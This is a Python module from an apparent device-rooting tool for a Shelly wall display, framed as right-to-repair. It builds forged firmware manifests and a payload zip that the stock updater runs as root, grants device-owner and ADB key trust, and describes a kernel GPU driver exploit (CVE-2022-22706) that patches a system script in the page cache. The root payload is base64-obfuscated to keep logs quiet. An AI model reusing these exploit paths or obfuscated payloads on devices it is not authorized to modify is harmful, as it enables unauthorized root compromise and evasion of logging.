def parse_manifest(raw: str | None) -> dict[str, Any]:
    """A firmware manifest as a dict ({} when it is not one)."""
    try:
        value = json.loads(raw) if raw else None
    except ValueError:
        value = None
    return value if isinstance(value, dict) else {}


def same_version(manifest_version: Any, installed: str | None) -> bool:
    """Whether a firmware version ("2.8.2") is the installed one ("2.8.2" or "2.8.2-7bb488885")."""
    if not manifest_version or not installed:
        return False
    mv, iv = str(manifest_version), str(installed)
    return mv == iv or iv.startswith(mv + "-")


def version_key(version: Any) -> tuple[int, ...] | None:
    """Version "2.6.0" or "2.6.0-0c778f4b" as (2, 6, 0); None without a number."""
    nums = re.findall(r"\d+", str(version or "").split("-")[0])
    return tuple(int(n) for n in nums) if nums else None


FirmwareMatch = Literal["same", "newer", "older", "unknown"]


def compare_firmware(official_version: Any, installed: str | None) -> FirmwareMatch:
    """How the official zip's version relates to the installed firmware.

    A lost race lets the stock updater install the official zip for real: the same version only
    reinstalls it, a newer one updates the display, an older one would downgrade it (never allowed).
    """
    if same_version(official_version, installed):
        return "same"
    ours, theirs = version_key(official_version), version_key(installed)
    if ours is None or theirs is None:
        return "unknown"
    return "older" if ours < theirs else "newer"


def payload_manifest(official_raw: str | None, route: Route) -> str:
    """The manifest our payload zip carries.

    The swap can land before or after the stock script reads manifest.json, so ours has to pass the
    same checks: name WallDisplayV2 and the installed build id (the script writes it to
    /cache/.last_update). A genuine manifest of the installed version is the exact format.
    """
    official = parse_manifest(official_raw)
    if same_version(official.get("version"), route.stock_version) and official.get("name") and official.get("build_id"):
        return str(official_raw)
    manifest = dict(official)
    manifest["name"] = FW_NAME
    manifest["version"] = route.stock_version or str(manifest.get("version") or "0.0.0")
    manifest["build_id"] = route.build_id_hint or route.incremental or str(manifest.get("build_id") or "")
    return json.dumps(manifest, separators=(",", ":"))


def forge_manifest(route: Route) -> str:
    """The manifest our payload zip carries on the new primary path, SPACE-FORMATTED on purpose.

    the stock script runs 'echo $MANIFEST | jq' UNQUOTED, so compact json {"a":"b","c":"d"} triggers
    mksh BRACE EXPANSION and corrupts it; the spaces after the commas disable that. name must be
    WallDisplayV2 or the script refuses with UPDATE_INCOMPATIBLE. no firmware is needed here, so the
    build id is the installed one like payload_manifest derives it.
    """
    manifest = {
        "name": FW_NAME,
        "build_id": route.build_id_hint or route.incremental or "",
        "version": route.stock_version or "0.0.0",
    }
    return "{ " + ", ".join(f'"{k}": {json.dumps(v)}' for k, v in manifest.items()) + " }"


def _adb_key_line(adb_public_key: str | None) -> str:
    """trusts the adb key for the time after the reboot and only logs a failure"""
    if not adb_public_key:
        return ""
    return (
        f'  if {adb_key_command(adb_public_key)}; then echo "adb key trusted";'
        ' else echo "warn: could not trust the adb key"; fi\n'
    )


def payload_script(manifest: str, mode: PayloadMode, *, device_owner: bool = False, adb_key: str | None = None) -> str:
    """The updater-script of our payload zip."""
    body = PAYLOAD_RESTORE if mode == "restore" else PAYLOAD_INSTALL + (PAYLOAD_OWNER if device_owner else "")
    # the parent script writes VERSION to /cache/.last_update once we return: pin it to our build id so
    # the result is the same whichever side of its manifest read the swap landed on
    build_id = str(parse_manifest(manifest).get("build_id") or "")
    version_line = f"VERSION='{build_id}'" if re.fullmatch(r"[A-Za-z0-9._/+-]+", build_id) else ""
    script = (
        (PAYLOAD_HEAD + body + PAYLOAD_TAIL)
        .replace("VERSIONLINE", version_line)
        .replace("OWNERFILES", " ".join(OWNER_FILES))
        .replace("OWNERFILE", OWNER_FILE)
        .replace("SWAPFILES", " ".join(SWAP_FILES))
        .replace("POLICYFILE", POLICY_FILE)
        .replace("TMPDIR", TMP)
        .replace("PKGNAME", APP_PACKAGE)
        .replace("ADMINCOMP", ADMIN)
        .replace("ADMINFULL", ADMIN_FULL)
        .replace("PKGRE", APP_PACKAGE.replace(".", r"\."))
        .replace("STOCKRE", STOCK_PACKAGE.replace(".", r"\."))
        .replace("STOCKPKG", STOCK_PACKAGE)
        .replace("PORTNUM", str(ADB_PORT))
        # last so no other placeholder is replaced inside the key
        .replace("ADBKEYLINE", _adb_key_line(adb_key))
    )
    return script.replace("\r\n", "\n").replace("\r", "\n")


def build_payload(manifest: str, mode: PayloadMode, *, device_owner: bool = False, adb_key: str | None = None) -> bytes:
    """Our payload zip: the manifest and the updater-script the stock script sources as root."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("manifest.json", manifest)
        zf.writestr(
            "META-INF/com/google/android/updater-script",
            payload_script(manifest, mode, device_owner=device_owner, adb_key=adb_key),
        )
    return buffer.getvalue()


def apk_has_admin_receiver(apk: bytes) -> bool:
    """Whether the app can be the device owner (the receiver class is in its dex)."""
    try:
        with zipfile.ZipFile(io.BytesIO(apk)) as zf:
            return any(RECEIVER_CLASS in zf.read(n) for n in zf.namelist() if re.fullmatch(r"classes\d*\.dex", n))
    except (OSError, zipfile.BadZipFile):
        return False


def owner_status(dump: str) -> tuple[bool, bool]:
    """(device owner, active admin) of ShellyElevate as 'dumpsys device_policy' reports it."""
    owner = re.search(r"Device Owner:\s*\n\s*admin=ComponentInfo\{" + re.escape(APP_PACKAGE) + "/", dump) is not None
    admin = False
    lines = dump.splitlines()
    for i, line in enumerate(lines):
        if "Enabled Device Admins" not in line:
            continue
        indent = len(line) - len(line.lstrip())
        for sub in lines[i + 1 :]:
            if sub.strip() and len(sub) - len(sub.lstrip()) <= indent:
                break
            if sub.strip().startswith(APP_PACKAGE + "/"):
                admin = True
    return owner, admin


# -------------------------------------------- gen2 primary: mali gpu page cache root (no firmware)
#
# The forge above gets root by forging the two signature gates of the stock updater. Newer firmware
# (2.8.7) verifies the whole update signature for real, so that gate can no longer be forged (app
# issue #136). This path never touches the stock updater's signature flow: it roots through a
# Rockchip Mali Bifrost GPU driver bug (CVE-2022-22706 / CVE-2021-39793) with the same se_mali_root
# helper as tools/install.py of the app repository.
#
# kbase_jd_user_buf_pin_pages takes FOLL_WRITE from KBASE_REG_GPU_WR only, so a user buffer imported
# CPU_WR but not GPU_WR is pinned without FOLL_WRITE while its cpu mapping stays writable. Swapping
# the source for a read-only file mapping before the lazy pin yields a writable mapping of that file's
# page cache. The helper aims it at check_stargate_update.sh, replaces its first page with a tiny
# launcher that runs our payload as root on the cloud.shelly.update_arrived trigger, then restores the
# page. Nothing is written to /system on disk and a reboot drops the patched page, so an interrupted
# run cannot brick the display.
#
# UNTESTED ON HARDWARE. Ported from tools/install.py, which is itself not yet hardware-verified.

MALI_BIN = f"{TMP}/se_mali_root"
MALI_SCRIPT = f"{TMP}/se_root.sh"
MALI_RC = f"{TMP}/se_root.rc"
MALI_OUT = f"{TMP}/se_root.log"
MALI_HELPER_OUT = f"{TMP}/se_mali.out"

MALI_RUNNING = "pgrep -f 'se_mali_root'"
STOP_MALI = "pkill -f 'se_mali_root' 2>/dev/null; true"
MALI_CLEAN = f"rm -f {MALI_RC} {MALI_OUT} {MALI_HELPER_OUT} {PAYLOAD_LOG}; true"
READ_MALI_OUT = f"tail -c 400 {MALI_HELPER_OUT} 2>/dev/null"
MALI_CLEAR_TRIGGER = f"setprop {UPDATE_ARRIVED_PROP} ''"
MALI_CLEANUP = (
    f"{STOP_MALI}; {MALI_CLEAR_TRIGGER};"
    f" rm -f {MALI_BIN} {MALI_SCRIPT} {MALI_RC} {MALI_OUT} {MALI_HELPER_OUT} {PAYLOAD_APK}; true"
)


def mali_start_command(wait: int) -> str:
    """Start the helper detached so it outlives the ADB shell (see START_WATCHER for why).

    the helper patches the page cache, sets cloud.shelly.update_arrived itself so init runs the patched
    check_stargate_update.sh as root, waits for the payload's rc file, then restores the page.
    """
    return (
        f"chmod 755 {MALI_BIN}; chmod 644 {MALI_SCRIPT};"
        f" setsid {MALI_BIN} -w {wait} -t {STOCK_UPDATE_SCRIPT} -p {MALI_SCRIPT} -l {MALI_OUT} -r {MALI_RC}"
        f" >{MALI_HELPER_OUT} 2>&1 </dev/null & sleep 1"
    )


# the helper runs this payload as root. it is base64 packed so it is compact and quiet in logs; the
# body is the same root payload as the forge/race (payload_script), only standalone and not an
# updater-script sourced from a zip, so it carries no manifest and writes no VERSION line.
NOTICE_HEADER = """#!/system/bin/sh
# ShellyElevate root payload, base64 packed below. it lets the owner of this display install and run
# their own software on hardware they own (right to repair).
umask 022
se_obf_bin="/data/local/tmp/.se_mali_obf_$$.b64"
se_obf_sh="/data/local/tmp/.se_mali_obf_$$.sh"
cat > "$se_obf_bin" <<'SE_OBFUSCATED_BLOB_END'
"""

NOTICE_FOOTER = """SE_OBFUSCATED_BLOB_END
/system/bin/base64 -d "$se_obf_bin" > "$se_obf_sh"
rm -f "$se_obf_bin"
/system/bin/sh "$se_obf_sh"
se_rc=$?
rm -f "$se_obf_sh"
exit $se_rc
"""


def obfuscated_script(script: str) -> str:
    """Wrap the root payload in a base64 layer under a short header note (keeps logs quiet)."""
    blob = base64.b64encode(script.encode("utf-8")).decode("ascii")
    lines = "\n".join(blob[i : i + 76] for i in range(0, len(blob), 76))
    return NOTICE_HEADER + lines + "\n" + NOTICE_FOOTER


def mali_root_script(mode: PayloadMode, *, device_owner: bool = False, adb_key: str | None = None) -> str:
    """The standalone root payload the mali helper runs as uid 0 (no manifest, so no VERSION line)."""
    return obfuscated_script(payload_script("", mode, device_owner=device_owner, adb_key=adb_key))
